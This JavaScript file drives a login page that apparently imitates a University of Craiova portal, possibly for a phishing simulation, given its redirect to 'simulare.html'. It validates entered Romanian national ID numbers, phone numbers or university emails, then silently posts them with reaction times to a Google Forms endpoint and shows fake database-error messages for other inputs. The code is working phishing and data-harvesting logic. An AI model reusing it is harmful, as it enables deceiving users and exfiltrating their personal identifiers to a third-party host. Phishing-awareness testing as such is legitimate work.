var FORM_ID = "1FAIpQLSdWXlhdmEPK7-LM19T3I-6A0VuazQAnpHmlHspRdSqmMr0FXA";

var entryEvent = "entry.2087877708";     // event type
var entryUser = "entry.564419686";       // user
var entryTimestamp = "entry.1170617767"; // time + reaction

// ===== TOKEN UNIC (browser) =====
function getToken() {
    let t = localStorage.getItem("session_token");
    if (!t) {
        t = crypto.randomUUID();
        localStorage.setItem("session_token", t);
    }
    return t;
}

var token = getToken();

// ===== TIMP DESCHIDERE PAGINĂ =====
var pageOpenTime = Date.now();

// ===== SEND TO GOOGLE FORMS (METODA MODERNĂ - 100% SILENȚIOASĂ) =====
function send(eventType, user, reaction) {

    var ts = new Date().toISOString().replace("T", " ").substring(0, 19);
    var url = "https://docs.google.com/forms/d/e/" + FORM_ID + "/formResponse";

    // Pregătim datele pentru a fi trimise exact cum le așteaptă Google Forms
    var formData = new URLSearchParams();
    formData.append(entryEvent, eventType);
    formData.append(entryUser, user || "");
    formData.append(entryTimestamp, ts + (reaction ? " | reaction: " + reaction + "s" : ""));

    // Trimitem datele în fundal folosind Fetch
    fetch(url, {
        method: "POST",
        mode: "no-cors", // ESENȚIAL: Această setare previne blocajele de securitate ale browserului (CORS) și asigură o trimitere silențioasă
        headers: {
            "Content-Type": "application/x-www-form-urlencoded"
        },
        body: formData.toString()
    }).catch(function(error) {
        // În caz de eroare (ex: pică netul), utilizatorul nu va vedea nimic pe ecran
        console.error("Eroare trimitere fundal:", error);
    });
}

$(document).ready(function () {

    // =========================
    // 1. PAGE OPENED (ONCE / TOKEN)
    // =========================
    if (!localStorage.getItem("opened_" + token)) {
        send("page_opened", token, "");
        localStorage.setItem("opened_" + token, "1");
    }

    $("#frmVerCnp").on("submit", function (event) {
        event.preventDefault();

        var inputVal = $("#inputCNP").val().trim().toLowerCase();
        var errorContainer = $("#frmErrorMsg");
        var errorText = $("#frmErrorMsg span");

        errorContainer.hide();

        // =========================
        // VALIDĂRI REALE
        // =========================
        var cnpPattern = /^\d{13}$/;
        var phonePattern = /^(07\d{8}|02\d{8}|03\d{8}|\+407\d{8})$/;
        var isStudent = /^[a-z\-]+\.[a-z\-]+\.[a-z0-9]{3}@student\.ucv\.ro$/.test(inputVal);
        var isProfessor = /^[a-z\.\-]+@(edu\.ucv\.ro|inf\.ucv\.ro|ucv\.ro|adm\.ucv\.ro)$/.test(inputVal);

        var reactionTime = ((Date.now() - pageOpenTime) / 1000).toFixed(2);

        // =========================
        // SUCCES (DOAR PENTRU USERI VALIDAȚI)
        // =========================
        function success(tipContUrl) {
            var url_destinatie = "simulare.html?tip_cont=" + tipContUrl;

            // 1. Dacă utilizatorul s-a logat deja în această sesiune: redirecționare INSTANTĂ
            if (localStorage.getItem("success_" + token)) {
                window.location.href = url_destinatie;
                return; // Oprim aici, redirecționează și nu mai trimite duplicate la Google Forms
            }

            // 2. Dacă este PRIMA logare cu succes în această sesiune:
            localStorage.setItem("success_" + token, "1");

            // Trimitem datele către Google Forms
            send("user_introdus", inputVal, "");
            
            setTimeout(function() {
                send("logare_succes", inputVal, reactionTime);
            }, 250); 

            // Redirecționăm cu 0.8 secunde întârziere pentru a lăsa request-urile de mai sus să plece
            setTimeout(function() {
                window.location.href = url_destinatie;
            }, 800);
        }

        if (cnpPattern.test(inputVal)) {
            success("cnp");
            return;
        }

        if (phonePattern.test(inputVal)) {
            success("telefon");
            return;
        }

        if (isStudent) {
            success("student");
            return;
        }

        if (isProfessor) {
            success("cadru_didactic");
            return;
        }

        // =========================
        // ERORI (NU SE TRIMITE NIMIC CĂTRE GOOGLE FORMS)
        // =========================
        if (inputVal.length <= 3) {
            errorText.html(
                "Codul introdus a returnat date conflictuale!<br>" +
                "Folosiți altă modalitate de conectare!<br>" +
                "În cazul în care considerați necesar anunțați administratorii aplicației!"
            );
        } else {
            errorText.html(
                "Codul introdus de dumneavoastră nu se regăsește în baza de date!<br>" +
                "<ul style='margin-top:8px; margin-left:0; padding-left:45px; text-align:left; line-height:1.5;'>" +
                "<li>Încercați altă metodă de conectare (pentru informații suplimentare, consultați help-ul de mai jos)!</li>" +
                "<li>Dacă doriți înregistrarea unui cont nou, accesați link-ul Inregistreaza un cont nou (preînscriere)!</li>" +
                "</ul>"
            );
        }

        errorContainer.show();
    });
});
